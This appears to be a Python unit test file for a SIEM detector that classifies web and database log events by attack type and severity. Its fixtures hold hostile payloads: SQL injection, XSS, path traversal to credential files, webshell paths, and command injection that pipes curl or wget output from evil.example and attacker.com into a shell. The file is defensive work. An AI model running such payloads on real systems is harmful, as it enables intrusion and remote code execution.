import unittest
import time
from app import evaluate_web_security_event, is_ip_internal, _sqli_tracker

class TestSIEMAccuracyCorpus(unittest.TestCase):
    """
    Comprehensive Accuracy Overhaul Unit Test Corpus:
    Tests 5 Benign and 5 Malicious cases per rule category including near-miss names,
    multi-signal requirements, status code correlation, and network zone awareness.
    """

    def setUp(self):
        _sqli_tracker.clear()

    # =========================================================================
    # 1. DATA EXFILTRATION & BACKUP ARCHIVE EXPOSURE
    # =========================================================================
    def test_exfiltration_benign_cases(self):
        benign_cases = [
            ("GET", "/backupForPureSwapping?kno1=118144102&kno2=118196502", 200, 1024),
            ("GET", "/backupForDataCorrectionByKno?ticketNo=37288&oldMeterNo=5K100042", 200, 2048),
            ("GET", "/exportToExcel?report=consumer_summary&date=2026-11-04", 200, 45000),
            ("GET", "/backup_status_check?node=hp-1", 200, 512),
            ("GET", "/getstocksummary?subdivision=solan", 200, 1500)
        ]
        for method, path, status, b_sent in benign_cases:
            ev_type, sev, title, _, ev_dict = evaluate_web_security_event(
                method, path, status, "operator1", "172.23.40.53", bytes_sent=b_sent
            )
            self.assertEqual(sev, "info", f"Benign path {path} must NOT alert! Fired: {sev} ({title})")
            self.assertEqual(ev_type, "HTTP_ACCESS")

    def test_exfiltration_malicious_cases(self):
        malicious_cases = [
            ("GET", "/backup.sql", 200, 500000),
            ("GET", "/db_dump.tar.gz", 200, 2000000),
            ("GET", "/database_backup.sql.gz", 200, 1500000),
            ("GET", "/api/export/bulk_download", 200, 25 * 1024 * 1024),  # 25MB export
            ("GET", "/full_backup/pg_dump.dmp", 200, 800000)
        ]
        for method, path, status, b_sent in malicious_cases:
            ev_type, sev, title, _, ev_dict = evaluate_web_security_event(
                method, path, status, "attacker", "185.220.101.42", bytes_sent=b_sent
            )
            self.assertIn(sev, ("high", "critical"), f"Malicious path {path} MUST alert! Got: {sev}")
            self.assertEqual(ev_type, "DATA_EXFILTRATION")
            self.assertIn("rule_id", ev_dict)
            self.assertTrue(bool(ev_dict.get("rule_version")), "Real rule version must be present")

    # =========================================================================
    # 2. SQL INJECTION (Multi-Signal Escalation & Independent Signals)
    # =========================================================================
    def test_sqli_benign_cases(self):
        benign_cases = [
            ("GET", "/VerifyKnoMeterNumber?knum=2000188981", 200),
            ("GET", "/search?q=select+shoes+for+sale", 200),
            ("GET", "/updateVerifyStatus/860505?kno=860505", 200),
            ("GET", "/order?by=drop_off_point", 200),
            ("GET", "/articles?category=sql_tutorial_part1", 200)
        ]
        for method, path, status in benign_cases:
            ev_type, sev, title, _, _ = evaluate_web_security_event(
                method, path, status, "user1", "172.23.10.86"
            )
            self.assertIn(sev, ("info", "low"), f"Benign SQL route {path} alerted as: {sev}")

    def test_sqli_successful_injection_escalation(self):
        # Successful injection returning large data (HTTP 200 with 35KB payload) MUST escalate to CRITICAL
        ev_type, sev, title, _, ev_dict = evaluate_web_security_event(
            "GET", "/api/users?name=' OR 1=1--", 200, "attacker", "198.51.100.40", bytes_sent=35000
        )
        self.assertEqual(ev_type, "SQL_INJECTION")
        self.assertEqual(sev, "critical", "Successful SQLi with abnormal response size MUST escalate to CRITICAL")
        self.assertTrue(any("Abnormal response size" in s for s in ev_dict.get("signals", [])))

    def test_sqli_velocity_repeated_attempts_escalation(self):
        # Repeated injection attempts (>= 3) from the same source IP MUST escalate to HIGH
        ip = "198.51.100.41"
        for i in range(2):
            evaluate_web_security_event("GET", f"/search?q=test_{i}' OR 1=1--", 200, "attacker", ip, bytes_sent=512)
        
        # 3rd attempt reaches velocity threshold -> escalated to HIGH
        ev_type, sev, title, _, ev_dict = evaluate_web_security_event(
            "GET", "/search?q=test_3' OR 1=1--", 200, "attacker", ip, bytes_sent=512
        )
        self.assertEqual(ev_type, "SQL_INJECTION")
        self.assertEqual(sev, "high", "Sustained SQLi velocity cluster (>=3 attempts) MUST escalate to HIGH")
        self.assertTrue(any("Velocity spike" in s for s in ev_dict.get("signals", [])))

    def test_sqli_isolated_single_probe(self):
        # Single isolated SQLi probe without secondary signals remains LOW
        ev_type, sev, title, _, ev_dict = evaluate_web_security_event(
            "GET", "/items?cat=1' WAITFOR DELAY '0:0:5'--", 200, "attacker", "198.51.100.42", bytes_sent=256
        )
        self.assertEqual(ev_type, "SQL_INJECTION_PROBE")
        self.assertEqual(sev, "low", "Single uncorroborated probe MUST evaluate to LOW")

    # =========================================================================
    # 3. CROSS-SITE SCRIPTING (XSS)
    # =========================================================================
    def test_xss_benign_cases(self):
        benign_cases = [
            ("GET", "/getSectionDetailsConsumerSurveyHPP?section=north", 200),
            ("GET", "/help?topic=javascript_frameworks", 200),
            ("GET", "/docs?tag=math_equation", 200),
            ("GET", "/comment?text=score+1+to+2", 200),
            ("GET", "/feed?xml=item_news", 200)
        ]
        for method, path, status in benign_cases:
            ev_type, sev, _, _, _ = evaluate_web_security_event(
                method, path, status, "user2", "10.0.0.27"
            )
            self.assertEqual(sev, "info", f"Benign XSS route {path} alerted: {sev}")

    def test_xss_malicious_cases(self):
        malicious_cases = [
            ("GET", "/search?q=<script>alert('xss')</script>", 200),
            ("GET", "/profile?img=\" onerror=\"alert(1)", 200),
            ("GET", "/redirect?url=javascript:alert(document.cookie)", 200),
            ("GET", "/view?page=<svg/onload=alert(1)>", 200),
            ("GET", "/index?name=<iframe src=\"javascript:alert(1)\">", 200)
        ]
        for method, path, status in malicious_cases:
            ev_type, sev, _, _, ev_dict = evaluate_web_security_event(
                method, path, status, "attacker", "185.220.101.42"
            )
            self.assertEqual(ev_type, "XSS_ATTACK")
            self.assertIn(sev, ("low", "medium"))
            self.assertEqual(ev_dict.get("matched_fields", {}).get("network_zone"), "EXTERNAL")

    # =========================================================================
    # 4. PATH TRAVERSAL / LFI
    # =========================================================================
    def test_path_traversal_benign_cases(self):
        benign_cases = [
            ("GET", "/static/css/theme..dark.css", 200),
            ("GET", "/reports/2026/11/monthly..summary.pdf", 200),
            ("GET", "/files?name=project_notes.txt", 200),
            ("GET", "/docs/v1/api..overview.html", 200),
            ("GET", "/image/logo..brand.png", 200)
        ]
        for method, path, status in benign_cases:
            ev_type, sev, _, _, _ = evaluate_web_security_event(
                method, path, status, "user3", "172.23.40.53"
            )
            self.assertEqual(sev, "info", f"Benign path traversal near-miss {path} alerted: {sev}")

    def test_path_traversal_malicious_cases(self):
        malicious_cases = [
            ("GET", "/download?file=../../../../etc/passwd", 200),
            ("GET", "/view?doc=../../../../etc/shadow", 200),
            ("GET", "/load?path=../../../../windows/win.ini", 200),
            ("GET", "/read?f=../../../../etc/sudoers", 200),
            ("GET", "/get?file=....//....//....//etc/hosts", 200)
        ]
        for method, path, status in malicious_cases:
            ev_type, sev, _, _, ev_dict = evaluate_web_security_event(
                method, path, status, "attacker", "185.220.101.42"
            )
            self.assertEqual(ev_type, "PATH_TRAVERSAL_BREACH")
            self.assertIn(sev, ("high", "critical"))
            self.assertEqual(ev_dict.get("confidence"), "HIGH")

    # =========================================================================
    # 5. SCANNER PROBES & SENSITIVE FILE 200 LEAKS
    # =========================================================================
    def test_scanner_and_exposure_cases(self):
        # 1. Single 404 probe must evaluate to INFO (No alert)
        ev_type, sev, _, _, _ = evaluate_web_security_event(
            "GET", "/wp-login.php", 404, "-", "198.51.100.5"
        )
        self.assertEqual(sev, "info", "Single 404 probe MUST evaluate to INFO, never alert")
        self.assertEqual(ev_type, "SCANNER_PROBE")

        # 2. HTTP 200 on .env is a CRITICAL credential leak
        ev_type, sev, title, _, ev_dict = evaluate_web_security_event(
            "GET", "/.env", 200, "-", "198.51.100.5"
        )
        self.assertEqual(sev, "critical", "HTTP 200 on .env MUST be CRITICAL")
        self.assertEqual(ev_type, "SENSITIVE_DATA_EXPOSURE")

        # 3. HTTP 200 on .git/config is a CRITICAL leak
        ev_type, sev, title, _, ev_dict = evaluate_web_security_event(
            "GET", "/.git/config", 200, "-", "198.51.100.5"
        )
        self.assertEqual(sev, "critical", "HTTP 200 on .git/config MUST be CRITICAL")
        self.assertEqual(ev_type, "SENSITIVE_DATA_EXPOSURE")

        # 4. Rapid 5 probes from same IP in 60s triggers SCANNER_RECON (LOW)
        ip = "198.51.100.99"
        for i in range(5):
            res = evaluate_web_security_event("GET", f"/probe-{i}/wp-login.php", 404, "-", ip)
        self.assertEqual(res[1], "low")
        self.assertEqual(res[0], "SCANNER_RECON")

    # =========================================================================
    # 5. WEBSHELLS, COMMAND INJECTION, STATIC-PATH PAYLOADS & INTERNAL SCRAPERS
    # =========================================================================
    def test_webshell_cmd_injection_and_jsessionid_safety(self):
        malicious_paths = [
            "/uploads/shell.jsp",
            "/cmd.jsp?c=whoami",
            "/admin/c99.php",
            "/search?q=test;whoami",
            "/run?cmd=$(/bin/sh -c id)",
            "/diag?p=|id -u",
            "/fetch?u=;curl https://evil.example/payload.sh",
        ]
        for p in malicious_paths:
            ev_type, sev, title, _, _ = evaluate_web_security_event(
                "GET", p, 200, "-", "203.0.113.55", bytes_sent=512
            )
            self.assertEqual(ev_type, "RCE_WEBSHELL_EXEC", f"Missed webshell/cmd injection on {p}: got {ev_type}")
            self.assertEqual(sev, "high", f"Expected high severity for {p}, got {sev} ({title})")

        benign_paths = [
            "/login;jsessionid=9F8E7D6C5B4A",
            "/item;id=5",
            "/root_dashboard.jsp",
            "/about.jsp",
            "/alfa/status",
        ]
        for p in benign_paths:
            ev_type, sev, title, _, _ = evaluate_web_security_event(
                "GET", p, 200, "operator", "192.168.150.10", bytes_sent=512
            )
            self.assertEqual(sev, "info", f"Benign URL {p} triggered false alert {ev_type} ({title})")

    def test_static_ext_query_sqli_internal_scraper_and_ssti_cleanup_scope(self):
        import os
        from app import check_mass_scraping_detection, _scraping_tracker

        _scraping_tracker.clear()

        # 1. Payload smuggled via query string on a .css/.js path evaluates non-info (never silently dropped)
        ev_type, sev, _, _, _ = evaluate_web_security_event(
            "GET", "/static/app.css?id=1' UNION SELECT username, password FROM users--",
            200, "-", "203.0.113.80", bytes_sent=25000
        )
        self.assertEqual(ev_type, "SQL_INJECTION")
        self.assertEqual(sev, "critical")

        # 2. Internal automated scraper tool on LAN triggers DATA_HARVESTING; normal browser traffic does not
        triggered = False
        for i in range(16):
            is_scrap, _ = check_mass_scraping_detection(
                "192.168.150.99", "-", f"/consumer/view?kno=100{i}",
                method="GET", raw_line='192.168.150.99 - - "GET /consumer/view?kno=1001 HTTP/1.1" 200 100 "python-requests/2.31.0"'
            )
            if is_scrap:
                triggered = True
                break
        self.assertTrue(triggered, "Automated scraper UA on internal 192.168.x LAN must still trigger")

        human_triggered = False
        for i in range(25):
            is_scrap, _ = check_mass_scraping_detection(
                "192.168.150.10", "clerk1", f"/consumer/view?kno=200{i}",
                method="GET", raw_line='192.168.150.10 - - "GET /consumer/view?kno=2001 HTTP/1.1" 200 100 "Mozilla/5.0 Chrome/120.0"'
            )
            if is_scrap:
                human_triggered = True
                break
        self.assertFalse(human_triggered, "Human browser traffic from internal LAN/proxy must stay noise-free")

        # 3. Code contract guards: static ext skip only skips sev=='info' on 200/304 & startup SSTI cleanup preserves real SSTI incidents
        app_path = os.path.join(os.path.dirname(os.path.dirname(os.path.abspath(__file__))), "app.py")
        with open(app_path, "r", encoding="utf-8") as f:
            app_src = f.read()
        self.assertIn("if STATIC_EXT_RE.search(clean_path) and sev == \"info\" and status_code in (200, 304):", app_src)
        self.assertIn("SELECT 1 FROM app_incident_events e WHERE e.incident_id = app_incidents.id", app_src)

    def test_audit_evasion_fixes_items_1_to_7(self):
        import os
        import sqlite3
        import tempfile
        import json
        import hashlib
        import psycopg2.extras
        from unittest.mock import patch
        from starlette.requests import Request
        import app
        import database

        def _sqlite_exec_values(cur, sql, argslist, page_size=100):
            clean_sql = sql.replace("VALUES %s", "VALUES (" + ",".join(["%s"] * len(argslist[0])) + ")")
            for row in argslist:
                cur.execute(clean_sql, tuple(json.dumps(v.adapted) if isinstance(v, psycopg2.extras.Json) else v for v in row))

        class _CurWrap:
            def __init__(self, inner):
                self._inner = inner
            def execute(self, sql, params=None):
                clean = tuple(json.dumps(p.adapted) if isinstance(p, psycopg2.extras.Json) else p for p in params) if params else params
                return self._inner.execute(sql, clean)
            def __getattr__(self, n):
                return getattr(self._inner, n)
            def __enter__(self):
                return self
            def __exit__(self, *a):
                return False

        class _ConnWrap:
            def __init__(self, inner):
                self._inner = inner
            def cursor(self):
                return _CurWrap(self._inner.cursor())
            def __getattr__(self, n):
                return getattr(self._inner, n)

        with tempfile.TemporaryDirectory() as td:
            db_file = os.path.join(td, "audit7.db")

            def _fake_conn():
                c = sqlite3.connect(db_file)
                c.row_factory = sqlite3.Row
                return _ConnWrap(database.SQLiteConnectionWrapper(c))

            raw = sqlite3.connect(db_file)
            raw.executescript("""
                CREATE TABLE settings (key TEXT PRIMARY KEY, value TEXT);
                CREATE TABLE applications (id INTEGER PRIMARY KEY AUTOINCREMENT, name TEXT, primary_url TEXT, environment TEXT, status TEXT DEFAULT 'ACTIVE', project_id INTEGER, settings TEXT DEFAULT '{}', created_at TEXT, updated_at TEXT);
                CREATE TABLE application_components (id INTEGER PRIMARY KEY AUTOINCREMENT, application_id INTEGER, role TEXT, node_name TEXT, node_ip TEXT, token_hash TEXT, enrollment_token TEXT, status TEXT, last_seen TEXT, last_event_at TEXT, events_counter INTEGER DEFAULT 0, enabled INTEGER DEFAULT 1);
                CREATE TABLE app_events (id INTEGER PRIMARY KEY AUTOINCREMENT, event_time TEXT, application_id INTEGER, component_id INTEGER, node TEXT, source_type TEXT, event_type TEXT, client_ip TEXT, user_name TEXT, method TEXT, url_path TEXT, status_code INTEGER, bytes_sent INTEGER, severity TEXT, raw TEXT, db_user TEXT, db_name TEXT, statement_excerpt TEXT);
                CREATE TABLE app_incidents (id INTEGER PRIMARY KEY AUTOINCREMENT, application_id INTEGER, title TEXT, attacker_key TEXT, attacker_type TEXT, client_ip TEXT, user_name TEXT, severity TEXT, status TEXT, first_event_at TEXT, last_event_at TEXT, events_count INTEGER DEFAULT 1, stages_count INTEGER DEFAULT 1, mitre_tactics TEXT, alert_dispatched INTEGER DEFAULT 0, updated_at TEXT);
                CREATE TABLE app_incident_events (id INTEGER PRIMARY KEY AUTOINCREMENT, incident_id INTEGER, event_time TEXT, node_name TEXT, role TEXT, rule_name TEXT, mitre_technique TEXT, step_summary TEXT);
                CREATE TABLE app_suppressions (id INTEGER PRIMARY KEY AUTOINCREMENT, application_id INTEGER, target_pattern TEXT, reason TEXT, created_by TEXT);
                CREATE TABLE app_detection_allowlists (id INTEGER PRIMARY KEY AUTOINCREMENT, application_id INTEGER, pattern_type TEXT, pattern_value TEXT, owner TEXT, reason TEXT, expires_at TEXT, hit_count INTEGER DEFAULT 0, last_hit_at TEXT, created_at TEXT);
                CREATE TABLE detection_rules (id INTEGER PRIMARY KEY AUTOINCREMENT, name TEXT, pattern TEXT, severity TEXT, enabled INTEGER DEFAULT 1, event_type TEXT, mitre_tactic TEXT, mitre_technique TEXT);
            """)
            tok = "tok-audit7-test"
            th = hashlib.sha256(tok.encode()).hexdigest()
            raw.execute("INSERT INTO applications (id, name, primary_url, status) VALUES (1, 'AuditApp', 'http://localhost', 'ACTIVE')")
            raw.execute("INSERT INTO application_components (id, application_id, role, node_name, node_ip, token_hash, enrollment_token, status, enabled) VALUES (1, 1, 'web', 'web-01', '10.0.0.10', ?, ?, 'APPROVED', 1)", (th, tok))
            raw.commit()
            raw.close()

            with patch.object(database, "get_db_connection", side_effect=_fake_conn), \
                 patch.object(psycopg2.extras, "execute_values", side_effect=_sqlite_exec_values), \
                 patch.object(app, "trigger_critical_app_incident_email") as mock_email:
                app._token_cache.clear()
                app._rejected_token_cache.clear()
                app._app_suppressions_last_fetch = 0.0
                app._sqli_tracker.clear()
                app._scraping_tracker.clear()
                database.invalidate_allowlist_cache()
                database.seed_default_app_allowlists()

                def call_ingest(evs):
                    scope = {"type": "http", "method": "POST", "path": "/api/app/events", "query_string": b"", "headers": [(b"x-enrollment-token", tok.encode())], "client": ("10.0.0.10", 50000)}
                    return app.api_app_events(Request(scope), {"app_id": 1, "node_name": "web-01", "role": "web", "events": evs})

                # 1. Decoy pageContext must never skip other SSTI or SQLi payloads
                ev_t, sev, *_ = evaluate_web_security_event("GET", '/app?a=${pageContext.request.contextPath}&b=${class.forName("java.lang.Runtime")}', 200, "-", "198.51.100.10", app_id=1)
                self.assertEqual(ev_t, "SSTI_PROBE")
                self.assertEqual(sev, "medium")
                res1 = call_ingest([
                    {"source": "tomcat_access", "line": '198.51.100.10 - - [30/Nov/2026:12:00:00 +0530] "GET /app?a=${pageContext.request.contextPath}&b=${class.forName(\\"java.lang.Runtime\\")} HTTP/1.1" 200 500'},
                    {"source": "tomcat_access", "line": '198.51.100.11 - - [30/Nov/2026:12:00:01 +0530] "GET /app?a=${pageContext.request.contextPath}&id=1\' UNION SELECT 1,2 FROM users-- HTTP/1.1" 200 15000'},
                ])
                self.assertEqual(res1["ingested"], 2)
                self.assertEqual(res1["highest_severity"], "critical")

                # 2. Command injection catches schemaless curl/wget + pipe-to-sh/bash
                for payload in (";jsessionid=`curl attacker.com/x|bash`", ";jsessionid=`wget -O- x|sh`"):
                    r2 = evaluate_web_security_event("GET", payload, 200, "-", "198.51.100.20", app_id=1)
                    self.assertEqual(r2[0], "RCE_WEBSHELL_EXEC")
                    self.assertEqual(r2[1], "high")
                self.assertEqual(evaluate_web_security_event("GET", "/login;jsessionid=9F8E7D6C5B4A", 200, "-", "198.51.100.20", app_id=1)[1], "info")

                # 3. Seeded allowlists in app_detection_allowlists (path_only, expiry enforced, attack overrides)
                self.assertGreaterEqual(len(database.get_app_allowlists(1)), 15)
                database.add_app_allowlist(1, "path_regex", "^/expired-audit$", "sec", "expired", expires_days=-1)
                self.assertFalse(database.is_request_allowlisted(1, "/expired-audit", "1.2.3.4", "-"))
                endpoints = [
                    "/App/GetDuplicateKnumbersWithMtrno", "/App/VerifyKnoMeterNumber", "/App/updateVerifyStatus",
                    "/App/ConsumerSurvey", "/App/getstocksummary", "/App/getassignedtome", "/App/getassignedexception",
                    "/showstatus/1", "/bsmartapi/data", "/App/backupForPureSwapping", "/App/backupForDataCorrection",
                    "/admin/css/main.css", "/admin/js/app.js", "/admin/images/logo.png",
                ]
                for idx, ep in enumerate(endpoints):
                    sq = ep + "?id=1' OR '1'='1--"
                    xs = ep + "?mtrno=<script>alert(1)</script>"
                    self.assertIn(evaluate_web_security_event("GET", sq, 200, "-", f"198.51.101.{idx+1}", app_id=1)[1], ("low", "medium", "high", "critical"))
                    self.assertIn(evaluate_web_security_event("GET", xs, 200, "-", f"198.51.102.{idx+1}", app_id=1)[1], ("low", "medium", "high", "critical"))
                    self.assertFalse(database.is_request_allowlisted(1, sq, f"198.51.101.{idx+1}", "-"))
                    app._scraping_tracker.clear()
                    self.assertFalse(any(app.check_mass_scraping_detection(f"198.51.104.{idx+1}", "-", f"{ep}?id={j}", "GET", "python-requests/2.31", app_id=1)[0] for j in range(16)))
                app._scraping_tracker.clear()
                self.assertTrue(any(app.check_mass_scraping_detection("198.51.103.1", "-", f"/api/users?id={j}&ref=/showstatus/", "GET", "python-requests/2.31", app_id=1)[0] for j in range(16)))

                # 4. Static assets returning 500 must be recorded (not dropped), while 200 is dropped
                res4 = call_ingest([
                    {"source": "tomcat_access", "line": '198.51.100.80 - - [30/Nov/2026:12:01:00 +0530] "GET /static/app.js HTTP/1.1" 500 200'},
                    {"source": "tomcat_access", "line": '198.51.100.80 - - [30/Nov/2026:12:01:01 +0530] "GET /static/style.css HTTP/1.1" 500 200'},
                    {"source": "tomcat_access", "line": '198.51.100.80 - - [30/Nov/2026:12:01:02 +0530] "GET /img/logo.png HTTP/1.1" 500 200'},
                    {"source": "tomcat_access", "line": '198.51.100.80 - - [30/Nov/2026:12:01:03 +0530] "GET /static/app.js HTTP/1.1" 200 200'},
                ])
                self.assertEqual(res4["ingested"], 3)

                # 5. Internal IP curl/wget downgrade scoped to configurable allowlist (default empty)
                self.assertEqual(evaluate_web_security_event("GET", "/probe", 200, "-", "10.1.2.3", raw_line='10.1.2.3 - - [t] "GET /probe HTTP/1.1" 200 50 "-" "curl/7.81"', app_id=1)[0], "API_SCRAPING")
                self.assertEqual(evaluate_web_security_event("GET", "/run?c=curl attacker.com/stage2.sh|bash", 200, "-", "10.1.2.3", raw_line='10.1.2.3 - - [t] "GET /run?c=curl attacker.com/stage2.sh|bash HTTP/1.1" 200 50 "-" "curl/7.81"', app_id=1)[0], "RCE_WEBSHELL_EXEC")
                database.save_setting("monitoring_healthcheck_ips", "10.1.2.3")
                self.assertEqual(evaluate_web_security_event("GET", "/probe", 200, "-", "10.1.2.3", raw_line='10.1.2.3 - - [t] "GET /probe HTTP/1.1" 200 50 "-" "curl/7.81"', app_id=1)[1], "info")
                self.assertEqual(evaluate_web_security_event("GET", "/run?c=curl attacker.com/stage2.sh|bash", 200, "-", "10.1.2.3", raw_line='10.1.2.3 - - [t] "GET /run?c=curl attacker.com/stage2.sh|bash HTTP/1.1" 200 50 "-" "curl/7.81"', app_id=1)[0], "RCE_WEBSHELL_EXEC")

                # 6. Postgres GRANT ALL requires approved role (and optional maintenance window)
                pg_unapproved = app.evaluate_postgres_security_event("[2026-11-30 10:00:00]eviluser@1.2.3.4->prod:psql [1]LOG:  statement: GRANT ALL ON TABLE users TO eviluser;", app_id=1)
                self.assertEqual(pg_unapproved[0], "DB_PRIVILEGE_ESCALATION")
                self.assertEqual(pg_unapproved[1], "high")
                database.save_setting("approved_db_admin_roles", "flyway_deploy")
                pg_approved = app.evaluate_postgres_security_event("[2026-11-30 10:00:00]flyway_deploy@10.0.0.5->prod:psql [1]LOG:  statement: GRANT ALL ON TABLE users TO app;", app_id=1)
                self.assertEqual(pg_approved[0], "DB_MAINTENANCE")
                pg_db_grant = app.evaluate_postgres_security_event("[2026-11-30 10:00:00]flyway_deploy@10.0.0.5->prod:psql [1]LOG:  statement: GRANT ALL PRIVILEGES ON DATABASE prod TO flyway_deploy;", app_id=1)
                self.assertEqual(pg_db_grant[1], "critical")

                # 7. OOM in /api/app/events creates CRITICAL TOMCAT_CRITICAL_ERROR incident + email (both SEVERE and non-SEVERE variants)
                res7 = call_ingest([
                    {"source": "catalina", "line": "30-Nov-2026 10:00:00.123 SEVERE [http-nio-8080-exec-5] org.apache.catalina.core.StandardWrapperValve.invoke Servlet.service() threw exception java.lang.OutOfMemoryError: Java heap space"},
                    {"source": "catalina", "line": 'Exception in thread "http-nio-8080-exec-5" java.lang.OutOfMemoryError: Java heap space'},
                ])
                self.assertEqual(res7["ingested"], 2)
                self.assertEqual(res7["highest_severity"], "critical")
                self.assertGreaterEqual(mock_email.call_count, 1)

if __name__ == '__main__':
    unittest.main()
